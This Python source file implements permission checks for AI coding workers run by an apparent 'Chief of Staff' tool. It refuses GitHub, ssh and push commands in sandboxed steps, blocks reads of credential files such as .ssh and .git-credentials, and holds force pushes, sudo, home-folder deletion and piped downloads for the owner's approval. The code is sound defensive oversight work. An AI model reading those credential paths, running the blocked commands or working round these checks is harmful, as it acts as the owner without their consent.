            if target == "~" or target.startswith("~/"):
                target = os.path.expanduser("~") + target[1:]  # noqa: PTH111
            folder = os.path.join(folder, target)  # noqa: PTH118
        elif CD_NAMED.search(" ".join(words)) or name in SHELL_READS:
            return ""
        elif name == "gh":
            found.add(folder)
    return found.pop() if len(found) == 1 else ""


def floor_shell(command: str, cwd: str, own: frozenset[str], request: Any) -> str | None:
    """The floor's reading of a command line (floor_denial): what it refuses as it is, and what
    waits for the owner's OK (Gated)."""
    if len(command) > MOST_LINE:
        return TOO_LONG
    unquoted = squashed(command)
    said = spoken(command)  # (What only prints or searches text says nothing here.)
    branches = OWN_BRANCHES.set(own)
    here = GH_HERE.set(line_folder(command, cwd, unquoted))
    line = GH_LINE.set((command, cwd))
    named = gh_repo_named(command)
    repo = GH_REPO_NAMED.set("" if named is None and GH_REPO_EARLIER.get() else named)
    remotes = REMOTES.set({})
    try:
        if "gh" in unquoted and (GH_WORD.search(command) or GH_WORD.search(unquoted)):
            if reason := gh_refusal(command, own) or gh_refusal_on_folder(command, cwd, own):
                return reason  # (An approval's words read as it runs too: RC5-2.)
            if approves(said) and (reason := gated(APPROVING)):
                return reason
        if not re.search(r"\bgit\b", command) and not re.search(r"\bgit\b", unquoted):
            return None
        return floor_git(command, cwd, own, request, said)
    finally:
        REMOTES.reset(remotes)
        GH_REPO_NAMED.reset(repo)
        GH_LINE.reset(line)
        GH_HERE.reset(here)
        OWN_BRANCHES.reset(branches)


def gh_refusal_on_folder(command: str, cwd: str, own: frozenset[str]) -> str | None:
    """gh_refusal again with gh's repository the folder's, where a `gh repo set-default` before
    the line's gh may have failed (EITHER: QA's G-3 on 0.1.77 RC3)."""
    chosen = gh_repoint(command, cwd)
    if not chosen or not chosen.startswith(EITHER):
        return None
    token = GH_PICK_FOLDER.set(True)
    try:
        return gh_refusal(command, own)
    finally:
        GH_PICK_FOLDER.reset(token)


def floor_git(command: str, cwd: str, own: frozenset[str], request: Any, said: str) -> str | None:
    """The floor's reading of a line's git: what it can't read, a push to the default branch, a
    force push or a deletion of a branch not the worker's own."""
    answers, settings, checked = ANSWERS.set({}), SETTINGS.set({}), CHECKED.set({})
    shell = SHELL.set(str(getattr(request, "shell", "") or ""))
    try:
        if too_complex(command, cwd):
            return TOO_COMPLEX
        if fed_script(command, cwd):
            return FED_SCRIPT
        reason = floor_pushes(command, cwd, own, said)
        if isinstance(reason, Gated) and repoints_before_push(command):
            token = WRITES_READ.set(False)  # (Held anyway, or only for what runs before it?)
            try:
                alone = floor_pushes(command, cwd, own, said)
            finally:
                WRITES_READ.reset(token)
            return gated(PUSH_REPOINTED) if alone is None else alone
        return reason
    finally:
        SHELL.reset(shell)
        CHECKED.reset(checked)
        SETTINGS.reset(settings)
        ANSWERS.reset(answers)


def floor_pushes(command: str, cwd: str, own: frozenset[str], said: str) -> str | None:
    """floor_git's reading of a line's pushes: one to the default branch, a force push or a
    deletion of a branch not the worker's own, one it can't read."""
    if reason := default_push_refusal(command, cwd):
        return reason
    found = judged(command, cwd)
    forced = forced_elsewhere(command, cwd, own, says=lambda _: floor_force(said), found=found)
    if forced and (reason := gated(FORCE_ELSEWHERE)):
        return reason
    added = line_remotes(command, cwd)
    rewrites, rewrite_said = (
        (lambda push: push.rewrites and not deletes_its_own(push, added)),
        (lambda _: floor_rewrite(said)),
    )
    if forced_elsewhere(command, cwd, own, rewrites, rewrite_said, found) and (
        reason := gated(REWRITE)
    ):
        return reason
    if pushes_unknown(command, cwd):
        return gated(UNREADABLE_PUSH)  # (0.1.77, R12: its card shows the line.)
    return None


def deletes_its_own(push: Push, added: dict[str, tuple[str, str]]) -> bool:
    """Whether a push's rewrite is only deleting the branches or tags it names (no `--prune`,
    `--mirror` or push options) in a repository the worker's own (repo_is_own): 0.1.77, the
    friction review's R7, as its main there runs at once."""
    return push.rewrites and not push.prunes and repo_is_own(push_repo(push, added))


def forced_elsewhere(
    command: str,
    cwd: str,
    own: frozenset[str],
    does: Callable[[Push], bool] = lambda push: push.forced,
    says: Callable[[str], bool] = lambda command: floor_force(command),
    found: list[Push] | None = None,
) -> bool:
    """Whether a line force-pushes (`--force`, `-f`, `--force-with-lease`, `+refspec`), or does
    what `does` says of a push (Push.rewrites: deletes, prunes, mirrors, hands push options), to
    a branch that is not one of `own`, or one it can't tell (as its words say, `says`:
    v0.1.42's rule, when no push read from the line does so). `found`: the line's pushes, when
    judged already."""
    found = judged(command, cwd) if found is None else found
    forced = [push for push in found if does(push)]
    if not forced:
        return says(command) and not found
    checked = checked_branches(found)
    added = line_remotes(command, cwd)
    for push in forced:
        if push.unknown or push.anonymous or push.branches is None:
            return True
        if not pushes_home(push, added):
            return True
        branches = set(push.branches)
        if push.bare_in is not None:
            bare, unknown, several = bare_reading(push, checked, command, cwd)
            if bare is None or unknown or several:
                return True
            branches |= bare
        if not branches or not branches <= own:
            return True
    return False


# A shepherd step (shepherd.py) runs in its worker under the step profile: an OS sandbox with no
# GitHub credentials and no route to GitHub, no MCP servers or plugins, a tool allowlist. These
# checks are its second line, applied while the step runs whatever the worker's mode: anything
# that could publish or reach GitHub is refused, however the line is written (quotes and
# backslashes are read through). Loose on purpose: a refusal costs the step one command.
STEP_GH = re.compile(r"(?:^|[\s;&|(`$/=!{])gh(?=$|[\s;&|)`}])")
STEP_SSH = re.compile(r"(?:^|[\s;&|(`$/=!{])(?:ssh|scp|sftp|ssh-add|ssh-agent)(?=$|[\s;&|)`}])")
STEP_GIT = re.compile(r"(?:^|[\s;&|(`$/=!{])git(?=$|[\s;&|)`}])")
STEP_GIT_WRITES = re.compile(
    r"\b(?:push|send-pack|remote|credential|insteadof|pushinsteadof|pushurl|subtree|"
    r"request-pull|http\.\S*extraheader|url\.)"
)
STEP_GITHUB = re.compile(
    r"(?:^|[^a-z0-9-])(?:[a-z0-9-]+\.)*(?:github\.com|githubusercontent\.com|github\.io|"
    r"githubassets\.com|ghcr\.io)(?![a-z0-9-])"
)
STEP_TOOLS = frozenset({"shepherd_result", "draft_github_review"})
# What a step never reads, besides what its sandbox denies: GitHub's and git's credentials.
STEP_SECRETS = (".config/gh", ".git-credentials", ".netrc", ".ssh", "Library/Keychains")


def step_denial(request: Any, folders: list[str], cwd: str = "") -> str | None:
    """Why a session in a shepherd step may not do this, or None. `folders`: where it may write
    (the worktree in use, the frozen worktrees, its step folder; temp is added). They and `cwd`,
    its worker's folder, are paths Chief of Staff named (after a task: "…-crash-after-push-…"):
    in a command line, what they say is no word of it."""
    kind = getattr(request, "kind", "")
    if kind == "shell":
        command = getattr(request, "full_command_text", "") or ""
        if len(command) > MOST_LINE:
            return f"Denied in a shepherd step: {TOO_LONG}."
        words = squashed(command)
        named = {squashed(path).rstrip("/") for path in (*folders, cwd) if path}
        for path in sorted(named, key=len, reverse=True):
            if path.count("/") >= 2:  # A full path, never a word git reads as a command.
                words = words.replace(path, "/folder")
        if STEP_GH.search(words):
            return "Denied in a shepherd step: gh is not available (Chief of Staff publishes)."
        if STEP_SSH.search(words):
            return "Denied in a shepherd step: ssh is not available."
        if STEP_GITHUB.search(words):
            return "Denied in a shepherd step: GitHub is not reachable from a step."
        if STEP_GIT.search(words) and (
            STEP_GIT_WRITES.search(words) or may_push(words) or may_alias(words)
        ):
            return (
                "Denied in a shepherd step: commit only; pushing, remotes and git's credentials "
                "are Chief of Staff's."
            )
        return None
    if kind == "write":
        target = getattr(request, "resolved_path", None) or getattr(request, "file_name", "") or ""
        allowed = [*folders, tempfile.gettempdir()]
        if not target or not any(within(target, folder) for folder in allowed if folder):
            return "Denied in a shepherd step: write only in the step's own folders."
        return None
    if kind == "read":
        target = getattr(request, "resolved_path", None) or getattr(request, "path", "") or ""
        home = str(Path.home())
        if any(within(target, str(Path(home) / secret)) for secret in STEP_SECRETS):
            return "Denied in a shepherd step: credentials are not readable."
        return None
    if kind == "custom-tool":
        if getattr(request, "tool_name", "") in STEP_TOOLS:
            return None
        return "Denied in a shepherd step: that tool is not available."
    # MCP servers, URLs, memories, hooks, extensions, workflows: none in a step.
    return f"Denied in a shepherd step: {kind or 'that'} is not available."


# Chief of Staff's own operations for the shepherd, checked before each is sent, in every mode:
# exactly the commands it means to run, never more. A push is a fast-forward of one ref to a
# commit by its full SHA, with an exact lease on the head it was planned on, to the head
# repository's https URL, hooks off; never a default or protected branch, never forced, never a
# deletion. A merge is head-matched and never `--admin`. GitHub writes go only to the endpoints
# a plan's operations use.
FULL_SHA = re.compile(r"[0-9a-f]{40}")
GITHUB_NAME = re.compile(r"[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+")
REF_NAME = re.compile(r"(?!-)(?!.*\.\.)(?!.*//)[A-Za-z0-9._/-]{1,250}(?<![./])")
MERGE_METHODS = frozenset({"--squash", "--merge", "--rebase"})
NEVER_FLAGS = frozenset(
    {"--admin", "--delete", "-d", "--force", "-f", "--mirror", "--all", "--tags", "--prune",
     "--delete-branch", "--auto", "--force-if-includes", "--set-upstream", "-u"}
)  # fmt: skip
API_WRITES = (
    re.compile(r"repos/[\w.-]+/[\w.-]+/pulls/\d+/comments/\d+/replies"),
    re.compile(r"repos/[\w.-]+/[\w.-]+/issues/\d+/comments"),
    re.compile(r"repos/[\w.-]+/[\w.-]+/pulls/\d+/requested_reviewers"),
    re.compile(r"repos/[\w.-]+/[\w.-]+/actions/runs/\d+/rerun-failed-jobs"),
)
RESOLVE_MUTATION = re.compile(
    r"mutation\(\$id:ID!\)\{resolveReviewThread\(input:\{threadId:\$id\}\)\{thread\{isResolved\}\}\}"
)


def operation_denial(operation: dict, argv: list[str], payload: dict | None = None) -> str | None:
    """Why Chief of Staff may not run this for a shepherd operation, or None. `operation`: what
    the plan bound (its kind; for a push the head repository, ref, planned head and commit, the
    repository's default branch and whether the branch is protected, as just read). `payload`:
    the body it sends (GitHub's asynchronous merge, for a PR in a stack)."""
    kind = operation.get("kind")
    words = [str(word) for word in argv]
    if kind in {"push", "merge"} and any(word in NEVER_FLAGS for word in words):
        return "refused: no deletion, force, --admin or auto-merge"
    if kind == "push":
        return push_denial(operation, words)
    if kind == "merge" and words[:2] == ["gh", "api"]:
        return merge_async_denial(operation, words, payload or {})
    if kind == "merge":
        if words[:3] != ["gh", "pr", "merge"] or len(words) != 7:
            return "refused: not a plain merge"
        url = f"https://github.com/{operation.get('repo')}/pull/{int(operation.get('number', 0))}"
        if words[3] != url or words[4] not in MERGE_METHODS or words[5] != "--match-head-commit":
            return "refused: a merge is of this PR, matched to its latest commit"
        if not FULL_SHA.fullmatch(words[6]) or words[6] != operation.get("head"):
            return "refused: the merge must be of the commit you accepted"
        return None
    if kind == "rerun":
        if (
            words[:3] == ["gh", "run", "rerun"]
            and len(words) == 7
            and words[3].isdigit()
            and words[4:6] == ["--failed", "--repo"]
            and GITHUB_NAME.fullmatch(words[6])
        ):
            return None
        return "refused: a rerun is of a run's failed jobs only"
    if kind in {"reply", "conversation-reply", "request-review", "resolve"}:
        if words[:2] != ["gh", "api"]:
            return "refused: not a GitHub API call"
        if kind == "resolve":
            if "graphql" in words and any(RESOLVE_MUTATION.fullmatch(w.removeprefix("query="))
                                          for w in words):  # fmt: skip
                return None
            return "refused: only a review thread is resolved"
        method = next((w.split("=", 1)[1] for w in words if w.startswith("--method=")), "GET")
        if method.upper() != "POST":
            return "refused: only new comments and review requests are written"
        paths = [w for w in words[2:] if w.startswith("repos/")]
        if len(paths) != 1 or not any(pattern.fullmatch(paths[0]) for pattern in API_WRITES):
            return "refused: not an endpoint a plan writes to"
        return None
    return f"refused: {kind or 'that'} is not an operation"


def merge_async_denial(operation: dict, words: list[str], payload: dict) -> str | None:
    """A PR in a stack merges only through GitHub's asynchronous merge: of this PR, directly
    (never a queue, never bypassing rules), at the commit accepted, in a way GitHub names."""
    path = f"repos/{operation.get('repo')}/pulls/{int(operation.get('number', 0))}/merge-async"
    if words != ["gh", "api", path, "--method=PUT", "--input=-"]:
        return "refused: a merge is of this PR, matched to its latest commit"
    if (
        set(payload) != {"sha", "merge_method", "merge_action"}
        or payload["merge_action"] != "direct_merge"
        or f"--{payload['merge_method']}" not in MERGE_METHODS
    ):
        return "refused: not a plain merge"
    if not FULL_SHA.fullmatch(str(payload["sha"])) or payload["sha"] != operation.get("head"):
        return "refused: the merge must be of the commit you accepted"
    return None


def push_denial(operation: dict, words: list[str]) -> str | None:
    repo, ref = str(operation.get("head_repo") or ""), str(operation.get("ref") or "")
    lease, commit = str(operation.get("lease") or ""), str(operation.get("commit") or "")
    if not (GITHUB_NAME.fullmatch(repo) and REF_NAME.fullmatch(ref)):
        return "refused: the PR's repository or branch is not known"
    if ref in DEFAULT_BRANCHES or ref == operation.get("default_branch"):
        return f"refused: {ref} is the repository's default branch"
    if operation.get("protected") is not False:
        return (
            "refused: the branch is protected"
            if operation.get("protected")
            else "refused: protection unknown (push it yourself)"
        )
    if not (FULL_SHA.fullmatch(lease) and FULL_SHA.fullmatch(commit)) or lease == commit:
        return "refused: a push needs the PR's planned commit and a new one, by their full SHAs"
    if "push" not in words:
        return "refused: not a push"
    at = words.index("push")
    before, after = words[:at], words[at + 1 :]
    if before[:1] != ["git"] or "core.hooksPath=/dev/null" not in before:
        return "refused: hooks must be off"
    expected = [
        "--no-verify",
        f"--force-with-lease=refs/heads/{ref}:{lease}",
        f"https://github.com/{repo}.git",
        f"{commit}:refs/heads/{ref}",
    ]
    if after != expected:
        return "refused: a push is one commit, leased, to the PR's own branch"
    return None


# Autopilot and the owner's own checks (0.1.80, the owner's call of Dec 25: "Autopilot allows every
# permission card itself, but the kinds that protect me"). While it is on, Autopilot answers a
# worker's command card with the owner's own Allow once (approvals.py), but for the checks that stop
# a worker acting as the owner, their long-standing list, which wait for them as before: a push to a
# default branch and a force push; what goes out in their voice (comments, replies, reviews and
# approvals, on GitHub or Slack); deleting repositories; their tokens and credentials; their own
# files (their checkouts, home dotfiles, anything outside the worker's folders); publishing and
# going public (a release in a public repository, a repository made public, a package); deleting
# the home folder and the like on their computer. Each reason the floor and Ask first can hold a
# command for (Gated.base: the reason as the code names it, before its card's words) is one of
# those (what only the owner allows, in their words), or "" (one Autopilot may allow). One that may
# be several, or that the floor can't read, is the owner's; so is one not listed (card_kind: None).
# Autopilot's OK lifts only what it may allow, wherever it is read (OWNERS_ONLY).
KIND_PUSH = "pushes to a default branch and force pushes"
KIND_VOICE = "what goes out in your voice"
KIND_REPO_DELETED = "deleting repositories"
KIND_CREDENTIALS = "anything with your tokens and credentials"
KIND_FILES = "changes to your own files"
KIND_PUBLIC = "publishing and making things public"
KIND_MACHINE = "deleting your home folder and harming this computer"
KIND_UNREAD = "what it can't read, which may act as you"
# A reason the table doesn't know (a new one): the owner's.
KIND_UNKNOWN = "checks Autopilot doesn't know"
# Ask first's own reasons, as shell_denial writes them (a Slack reader's network: SLACK_NETWORK).
ASK_GH_API = "writing to GitHub through gh api ({what})"
CARD_KINDS: dict[str, str] = {
    # A push to a default branch, and a force push; what moves a branch (or makes it the default).
    DEFAULT_PUSH: KIND_PUSH,
    PUSH_REPOINTED: KIND_PUSH,
    PUSH_UNCHAINED: KIND_PUSH,
    FORCE_ELSEWHERE: KIND_PUSH,
    REWRITE: KIND_PUSH,
    UNREADABLE_PUSH: KIND_PUSH,
    "force push": KIND_PUSH,
    "push to the default branch": KIND_PUSH,
    DEFAULT_COMMIT: KIND_PUSH,
    API_DEFAULT_COMMIT: KIND_PUSH,
    SYNCED: KIND_PUSH,
    DEFAULT_BRANCH: KIND_PUSH,
    "moving or deleting a branch or tag": KIND_PUSH,
    GQL_SAYS["deleteRef"]: KIND_PUSH,
    GQL_SAYS["updateRef"]: KIND_PUSH,
    GQL_SAYS["updateRefs"]: KIND_PUSH,
    GQL_SAYS["createCommitOnBranch"]: KIND_PUSH,
    # A PR's merge while the worker asks first, by gh, GitHub's API or its MCP server: it lands on
    # the PR's base, the default branch maybe (0.1.80 RC2, QA's B-1).
    MERGING_ASKS: KIND_PUSH,
    # (Protecting the default branch from pushes: unsure, so the owner's.)
    "changing branch protection": KIND_PUSH,
    # In the owner's voice: a comment, reply, review or approval; another's PR's words edited as
    # them (unsure: its title and body); a fork's run or a deployment approved, a commit's checks
    # set, as them; a deletion from issues (a reaction, which is someone's say; or what the floor
    # doesn't know there, which may be an issue's or a comment's words).
    APPROVING: KIND_VOICE,
    COMMENTING: KIND_VOICE,
    API_REVIEW_UNREAD: KIND_VOICE,
    PR_EDITED: KIND_VOICE,
    GQL_SAYS["updatePullRequest"]: KIND_VOICE,
    "approving a fork's workflow run or a deployment": KIND_VOICE,
    "setting a commit's checks": KIND_VOICE,
    "deleting from a repository's issues": KIND_VOICE,
    COMMENT_DELETED: KIND_VOICE,
    # Deleting a repository, or giving it away.
    GH_SAYS[("repo", "delete")]: KIND_REPO_DELETED,
    "transferring a repository to another owner": KIND_REPO_DELETED,
    # Tokens and credentials: secrets, keys, gh's sign-in and settings (where its token is), the
    # account's; what Actions may do (its token's permissions, the actions it runs: a workflow
    # given more could push, publish or use secrets).
    GH_SAYS[("secret", None)]: KIND_CREDENTIALS,
    GH_SAYS[("auth", None)]: KIND_CREDENTIALS,
    GH_SAYS[("config", None)]: KIND_CREDENTIALS,
    GH_SAYS[("ssh-key", None)]: KIND_CREDENTIALS,
    GH_SAYS[("gpg-key", None)]: KIND_CREDENTIALS,
    GH_SAYS[("repo", "deploy-key")]: KIND_CREDENTIALS,
    "changing secrets": KIND_CREDENTIALS,
    "changing a repository's deploy keys": KIND_CREDENTIALS,
    "changing account or organization settings": KIND_CREDENTIALS,
    "changing what Actions may run": KIND_CREDENTIALS,
    # The owner's own files and work: a write outside the worker's folders; gh's aliases and
    # extensions, kept in the owner's home (an extension runs code with their sign-in); a PR's
    # branch not its own deleted as it closes (someone's work, maybe the owner's).
    OUTSIDE_WRITE: KIND_FILES,
    BRANCH_DELETED: KIND_FILES,
    GH_SAYS[("alias", None)]: KIND_FILES,
    GH_SAYS[("extension", None)]: KIND_FILES,
    # Publishing and going public: a public (or internal, or unsaid) repository, a visibility
    # changed (or settings that may hold it: R3-1), a release in a repository that may be public
    # (or one deleted), a package or an image, a gist, a Pages site; an issue moved, a project
    # changed (either may go public), collaborators, webhooks and environments (unsure: who sees
    # it, where its events go, what deploys).
    PUBLIC_REPO: KIND_PUBLIC,
    INTERNAL_REPO: KIND_PUBLIC,
    UNSAID_REPO: KIND_PUBLIC,
    VISIBILITY: KIND_PUBLIC,
    REPO_SETTINGS: KIND_PUBLIC,
    GQL_SAYS["updateRepository"]: KIND_PUBLIC,
    PUBLIC_RELEASE: KIND_PUBLIC,
    MAYBE_PUBLIC_RELEASE: KIND_PUBLIC,
    UNTOLD_RELEASE: KIND_PUBLIC,
    GH_SAYS[("release", "delete")]: KIND_PUBLIC,
    GH_SAYS[("release", "delete-asset")]: KIND_PUBLIC,
    "deleting a release or its file": KIND_PUBLIC,
    PUBLISHING: KIND_PUBLIC,
    REPUBLISHING: KIND_PUBLIC,
    GH_SAYS[("gist", None)]: KIND_PUBLIC,
    "publishing a GitHub Pages site": KIND_PUBLIC,
    GH_SAYS[("issue", "transfer")]: KIND_PUBLIC,
    GH_SAYS[("project", None)]: KIND_PUBLIC,
    "changing a repository's collaborators and their permissions": KIND_PUBLIC,
    "changing a repository's webhooks": KIND_PUBLIC,
    "changing Actions variables or environments": KIND_PUBLIC,
    SHARED_VARIABLES: KIND_PUBLIC,
    # A worker that reads Slack reaching the network with what could carry what it read out: a
    # check that sends nothing runs with no card (0.1.80), so what still asks may make the
    # owner's Slack public.
    SLACK_NETWORK: KIND_PUBLIC,
    # Deleting the home folder, and the like on the owner's computer (or a codespace of theirs);
    # anything run with sudo, as root: a disk erased, the system's keychain deleted, any file of
    # theirs changed (0.1.80 RC2, QA's B-2).
    HOME_DELETED: KIND_MACHINE,
    SUDO_REFUSED: KIND_MACHINE,
    "recursive delete of home or root": KIND_MACHINE,
    "system-level destructive command": KIND_MACHINE,
    GH_SAYS[("codespace", None)]: KIND_MACHINE,
    # What the floor can't read, or that runs what it can't: any of those.
    GH_API_WRITE: KIND_UNREAD,
    GH_API_UNREAD: KIND_UNREAD,
    GQL_UNREAD: KIND_UNREAD,
    GQL_VARIABLES: KIND_UNREAD,
    GQL_UNKNOWN: KIND_UNREAD,
    GH_HELD_UNKNOWN: KIND_UNREAD,
    GH_HELD_WRITE: KIND_UNREAD,
    TOOL_HELD_UNKNOWN: KIND_UNREAD,
    GH_SAYS[("copilot", None)]: KIND_UNREAD,
    GH_SAYS[("preview", None)]: KIND_UNREAD,
    GH_SAYS[("agent-task", None)]: KIND_UNREAD,
    # With Ask first, a shell fed code that can't be read: what it runs may run sudo, or anything
    # (0.1.81 RC2, QA's E-2 and E-3).
    FED_UNKNOWN: KIND_UNREAD,
    # What Autopilot may allow: ordinary work the floor holds (an issue, a label or a milestone
    # deleted, a repository archived, unarchived or renamed, a repository's own Actions
    # variables), and what Ask first holds that the floor lets run (a download run, gh writes of
    # ordinary work: the floor holds every comment and approval on its own card; a merge is the
    # owner's, MERGING_ASKS).
    GH_SAYS[("issue", "delete")]: "",
    GH_SAYS[("repo", "archive")]: "",
    GH_SAYS[("repo", "unarchive")]: "",
    GH_SAYS[("repo", "rename")]: "",
    GH_SAYS[("repo", "autolink")]: "",
    GH_SAYS[("label", "delete")]: "",
    GH_SAYS[("variable", None)]: "",
    REPO_ARCHIVED: "",
    REPO_RENAMED: "",
    UNARCHIVING: "",
    LABEL_DELETED: "",
    MILESTONE_DELETED: "",
    GQL_SAYS["deleteIssue"]: "",
    GQL_SAYS["archiveRepository"]: "",
    PR_WRITES: "",
    "changing issues as the owner": "",
    "piping a download into a shell": "",
    "running a download in a shell": "",
    ASK_GH_API: "",
    TOOL_HELD: "",
}
# A reason made from a template (`… ({label})`): read by it, what it fills in any text.
CARD_FILLED = re.compile(r"\{\w+\}")
CARD_TEMPLATES = tuple(
    (re.compile("(?s:.+)".join(map(re.escape, CARD_FILLED.split(base)))), kind)
    for base, kind in CARD_KINDS.items()
    if CARD_FILLED.search(base)
)


def card_kind(base: str) -> str | None:
    """What of the owner's a card holds a command for, by its reason (Gated.base): one of the
    KIND_ phrases, "" for one Autopilot may allow, None for one CARD_KINDS doesn't list (the
    owner's, as one that is). A reason filled in from a template is read by it; where two read
    it, the owner's wins."""
    if not base:
        return None
    if (kind := CARD_KINDS.get(base)) is not None:
        return kind
    found = [kind for template, kind in CARD_TEMPLATES if template.fullmatch(base)]
    return next((kind for kind in found if kind), "" if found else None)
